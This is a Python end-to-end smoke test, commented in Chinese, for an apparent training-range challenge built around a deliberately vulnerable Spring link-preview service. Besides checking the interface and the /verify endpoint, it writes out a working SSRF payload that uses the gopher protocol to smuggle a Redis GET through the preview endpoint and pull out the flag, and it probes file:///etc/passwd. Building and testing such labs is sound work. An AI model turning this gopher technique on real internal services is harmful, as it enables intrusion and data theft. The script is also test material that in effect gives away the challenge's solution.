#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CNS-A 靶场场景 4（ssrf-java-spring）端到端冒烟测试。

仅依赖 Python 3 标准库，覆盖：
  1. /healthz 健康检查，且不泄露 flag
  2. 首页为浅色简洁的「素材预览 / 链接预览」工具，不含题面/Hint/Flag 表单/实现提示
  3. 静态资源可访问且不含实现提示或 flag
  4. 正常预览：演示文章、首页、/healthz 均返回标题/正文/状态
  5. 空链接、缺失 url 参数返回 400；file:// 被 fetcher 拒绝
  6. 直接以 HTTP 访问 Redis 不返回 flag（必须使用 gopher）
  7. SSRF：/api/preview 传入 gopher://redis:6379/_GET%20range%3Aflag%0D%0A，
     从预览内容的 Redis RESP 响应中提取 flag
  8. /verify 对错误、缺失、空值、非字符串 flag 返回 passed=false，对 SSRF 得到的 flag 返回 true
  9. 首页、健康检查、静态资源、示例页、/verify 响应与普通 HTTP 请求均不直接包含提取到的 flag

用法：
  python scripts/smoke_test.py \
      --base-url http://127.0.0.1:8080 \
      --expected-flag "flag{dev_ssrf_java_spring_2026}"

退出码：0 全部通过；1 存在失败项。
"""

from __future__ import annotations

import argparse
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from typing import Any

FLAG_KEY = "range:flag"
# 攻击负载：gopher 选择器以 "_" 开头时，curl 会把后续百分号编码内容原样发送给 Redis。
# 这里对键做 URL 编码：range:flag -> range%3Aflag，命令以 %0D%0A 结束。
GOPHER_URL = "gopher://redis:6379/_GET%20" + urllib.parse.quote(FLAG_KEY, safe="") + "%0D%0A"
FLAG_PATTERN = re.compile(r"flag\{[^}\r\n]+\}")
RESP_FLAG_PATTERN = re.compile(r"\$\d+\s*flag\{[^}\r\n]+\}")
FORBIDDEN_UI_TOKENS = (
    "SSRF", "ssrf", "gopher", "Gopher", "redis", "Redis",
    "flag{", "Flag", "提交 Flag", "提交flag", "题目描述", "Hint", "提示",
    "漏洞", "分值", "答案",
)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: D401
        return None


def make_opener(follow_redirects: bool = True) -> urllib.request.OpenerDirector:
    handlers: list[Any] = []
    if not follow_redirects:
        handlers.append(NoRedirect())
    return urllib.request.build_opener(*handlers)


def call(
    opener: urllib.request.OpenerDirector,
    method: str,
    url: str,
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 20.0,
) -> tuple[int, dict[str, str], str, str]:
    """返回 (status, headers, body_text, final_url)，4xx/5xx 不抛异常。"""
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=timeout) as resp:
            status = resp.status
            resp_headers = {k.lower(): v for k, v in resp.headers.items()}
            body = resp.read().decode("utf-8", errors="replace")
            return status, resp_headers, body, resp.geturl()
    except urllib.error.HTTPError as err:
        resp_headers = {k.lower(): v for k, v in err.headers.items()} if err.headers else {}
        body = err.read().decode("utf-8", errors="replace") if err.fp else ""
        return err.code, resp_headers, body, err.geturl()


def json_post(
    opener: urllib.request.OpenerDirector, url: str, payload: dict[str, Any]
) -> tuple[int, dict[str, str], str, str]:
    data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    return call(
        opener,
        "POST",
        url,
        data=data,
        headers={"Content-Type": "application/json; charset=utf-8", "Accept": "application/json"},
    )


def preview_url(base: str, target: str) -> str:
    return f"{base}/api/preview?" + urllib.parse.urlencode({"url": target})


def parse_json(body: str) -> dict[str, Any]:
    try:
        value = json.loads(body)
        return value if isinstance(value, dict) else {}
    except (ValueError, TypeError):
        return {}


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def main() -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    parser = argparse.ArgumentParser(description="ssrf-java-spring end-to-end smoke test")
    parser.add_argument("--base-url", default="http://127.0.0.1:8080", help="靶场实例访问地址")
    parser.add_argument(
        "--expected-flag",
        default="",
        help="可选：期望的 flag（调度器注入值）；不填则仅校验能从 SSRF 响应中提取 flag",
    )
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    expected_flag = args.expected_flag
    c = Checker()
    opener = make_opener(True)

    print(f"=== ssrf-java-spring smoke test | base={base} ===")
    print(f"[INFO] SSRF gopher payload: {GOPHER_URL}")

    # 1. 健康检查
    status, _, health_body, _ = call(opener, "GET", f"{base}/healthz")
    health = parse_json(health_body)
    c.check(
        "healthz returns 200 UP",
        status == 200 and health.get("status") == "UP",
        f"HTTP {status} {health_body.strip()}",
    )

    # 2. 首页为浅色简洁链接预览工具
    status, _, home_html, _ = call(opener, "GET", f"{base}/")
    c.check(
        "home page is the light link-preview tool",
        status == 200
        and "<title>素材预览</title>" in home_html
        and "链接预览" in home_html
        and "生成预览" in home_html
        and 'id="url-input"' in home_html
        and "/app.js" in home_html,
        f"HTTP {status} bytes={len(home_html.encode('utf-8'))}",
    )
    c.check(
        "home page hides challenge hints, flag form and implementation words",
        all(token not in home_html for token in FORBIDDEN_UI_TOKENS),
        "no SSRF/Redis/gopher/flag/hint words in HTML",
    )

    # 3. 静态资源
    status_js, _, app_js, _ = call(opener, "GET", f"{base}/app.js")
    status_css, _, style_css, _ = call(opener, "GET", f"{base}/style.css")
    c.check(
        "static assets are reachable and reveal no implementation hints",
        status_js == 200
        and status_css == 200
        and "生成预览" in app_js
        and all(token not in app_js for token in FORBIDDEN_UI_TOKENS)
        and "flag{" not in style_css,
        f"app.js HTTP {status_js}, style.css HTTP {status_css}",
    )

    # 4. 演示页面
    status, _, demo_html, _ = call(opener, "GET", f"{base}/demo/article.html")
    c.check(
        "demo article page is reachable",
        status == 200 and "<title>春季新品素材包 · 使用说明</title>" in demo_html,
        f"HTTP {status}",
    )

    # 5. 正常预览：演示文章
    status, headers, body, _ = call(
        opener, "GET", preview_url(base, "http://127.0.0.1:8080/demo/article.html")
    )
    result = parse_json(body)
    c.check(
        "normal preview of demo article returns title, content and status",
        status == 200
        and "application/json" in headers.get("content-type", "")
        and result.get("success") is True
        and "春季新品素材包" in result.get("title", "")
        and "素材概览" in result.get("content", "")
        and result.get("httpStatus") == 200
        and result.get("status") == "HTTP 200"
        and "text/html" in result.get("contentType", ""),
        f"HTTP {status} title={result.get('title')} status={result.get('status')} elapsedMs={result.get('elapsedMs')}",
    )

    # 6. 正常预览：首页
    status, _, body, _ = call(opener, "GET", preview_url(base, "http://127.0.0.1:8080/"))
    result = parse_json(body)
    c.check(
        "normal preview of app home page works",
        status == 200
        and result.get("success") is True
        and result.get("title") == "素材预览"
        and result.get("httpStatus") == 200
        and "粘贴一个链接" in result.get("content", ""),
        f"HTTP {status} title={result.get('title')} status={result.get('status')}",
    )

    # 7. 正常预览：/healthz
    status, _, body, _ = call(opener, "GET", preview_url(base, "http://127.0.0.1:8080/healthz"))
    result = parse_json(body)
    c.check(
        "normal preview of /healthz works and contains no flag",
        status == 200
        and result.get("success") is True
        and result.get("httpStatus") == 200
        and "UP" in result.get("content", "")
        and (not expected_flag or expected_flag not in body),
        f"HTTP {status} title={result.get('title')} content={result.get('content', '')[:60]}",
    )

    # 8. 错误输入
    status, _, body, _ = call(opener, "GET", f"{base}/api/preview?url=")
    error = parse_json(body)
    c.check(
        "empty url is rejected with 400",
        status == 400 and error.get("success") is False and bool(error.get("error")),
        f"HTTP {status} {body.strip()[:120]}",
    )
    status, _, body, _ = call(opener, "GET", f"{base}/api/preview")
    error = parse_json(body)
    c.check(
        "missing url parameter is rejected with 400",
        status == 400 and error.get("success") is False and bool(error.get("error")),
        f"HTTP {status} {body.strip()[:120]}",
    )

    # 9. 仅排除 file，避免读取本地文件
    status, _, body, _ = call(
        opener, "GET", preview_url(base, "file:///etc/passwd"), timeout=25.0
    )
    result = parse_json(body)
    c.check(
        "file:// scheme is refused by the fetcher",
        status == 200
        and result.get("success") is False
        and "root:" not in result.get("content", "")
        and bool(result.get("error")),
        f"HTTP {status} success={result.get('success')} error={str(result.get('error', ''))[:90]}",
    )

    # 10. 普通 HTTP 直连 Redis 读不到 flag（必须 gopher 协议走私）
    status, _, body, _ = call(opener, "GET", preview_url(base, "http://redis:6379/"), timeout=25.0)
    plain_redis = parse_json(body)
    c.check(
        "plain HTTP request to redis does not expose the stored flag",
        status == 200
        and FLAG_PATTERN.search(body) is None
        and FLAG_PATTERN.search(str(plain_redis.get("content", ""))) is None,
        f"HTTP {status} success={plain_redis.get('success')} error={str(plain_redis.get('error', ''))[:80]}",
    )

    # 11. 核心 SSRF 链：gopher 访问内网 Redis 读取 range:flag
    status, _, body, _ = call(opener, "GET", preview_url(base, GOPHER_URL), timeout=25.0)
    result = parse_json(body)
    content = str(result.get("content", ""))
    match = FLAG_PATTERN.search(content)
    extracted = match.group(0) if match else ""
    c.check(
        "SSRF gopher payload returns Redis bulk reply with flag",
        status == 200
        and result.get("success") is True
        and RESP_FLAG_PATTERN.search(content) is not None
        and extracted != "",
        f"HTTP {status} success={result.get('success')} content={content.strip()[:120]}",
    )
    if expected_flag:
        c.check(
            "extracted flag equals injected expected flag",
            extracted == expected_flag,
            f"expected={expected_flag} extracted={extracted}",
        )
    c.check(
        "gopher preview shows Redis host title and fetched status",
        result.get("title") == "redis:6379" and result.get("status") == "已获取",
        f"title={result.get('title')} status={result.get('status')} elapsedMs={result.get('elapsedMs')}",
    )

    # 12. /verify 负例
    status, _, body, _ = json_post(opener, f"{base}/verify", {"flag": "flag{definitely_wrong}"})
    c.check(
        "/verify rejects wrong flag",
        status == 200 and parse_json(body).get("passed") is False,
        f"HTTP {status} {body.strip()}",
    )
    status, _, body, _ = json_post(opener, f"{base}/verify", {"not_flag": "x"})
    c.check(
        "/verify treats missing flag as not passed",
        status == 200 and parse_json(body).get("passed") is False,
        f"HTTP {status} {body.strip()}",
    )
    status, _, body, _ = json_post(opener, f"{base}/verify", {"flag": ""})
    c.check(
        "/verify treats empty flag as not passed",
        status == 200 and parse_json(body).get("passed") is False,
        f"HTTP {status} {body.strip()}",
    )
    status, _, body, _ = json_post(opener, f"{base}/verify", {"flag": 12345})
    c.check(
        "/verify treats non-string flag as not passed",
        status == 200 and parse_json(body).get("passed") is False,
        f"HTTP {status} {body.strip()}",
    )

    # 13. /verify 正例：使用 SSRF 提取到的 flag
    status, _, verify_body, _ = json_post(opener, f"{base}/verify", {"flag": extracted})
    c.check(
        "/verify accepts flag extracted via SSRF and does not echo it",
        status == 200
        and parse_json(verify_body).get("passed") is True
        and extracted != ""
        and extracted not in verify_body,
        f"HTTP {status} {verify_body.strip()}",
    )

    # 14. 直接 HTTP 路径（GET /verify）经预览也拿不到 flag
    status, _, body, _ = call(opener, "GET", preview_url(base, "http://127.0.0.1:8080/verify"))
    result = parse_json(body)
    c.check(
        "previewing GET /verify does not leak flag",
        status == 200
        and result.get("success") is True
        and result.get("httpStatus") == 405
        and (extracted == "" or extracted not in body),
        f"HTTP {status} upstream_status={result.get('httpStatus')} content={str(result.get('content', ''))[:90]}",
    )

    # 15. 所有普通可访问面均不包含提取到的 flag
    leak_surfaces: list[tuple[str, str]] = []
    for path in ("/", "/healthz", "/app.js", "/style.css", "/demo/article.html"):
        _, _, text, _ = call(opener, "GET", f"{base}{path}")
        leak_surfaces.append((path, text))
    _, _, wrong_verify, _ = json_post(opener, f"{base}/verify", {"flag": "flag{still_wrong}"})
    leak_surfaces.append(("/verify (wrong flag response)", wrong_verify))
    c.check(
        "public pages, health, static assets and /verify never contain the extracted flag",
        extracted != "" and all(extracted not in text for _, text in leak_surfaces),
        "checked " + ", ".join(path for path, _ in leak_surfaces),
    )
    if expected_flag:
        c.check(
            "home page and health endpoint do not contain the expected flag",
            expected_flag not in home_html and expected_flag not in health_body,
            "no flag in HTML or health JSON",
        )

    total = c.passed + c.failed
    print(f"=== RESULT: {c.passed}/{total} checks passed, {c.failed} failed ===")
    return 0 if c.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
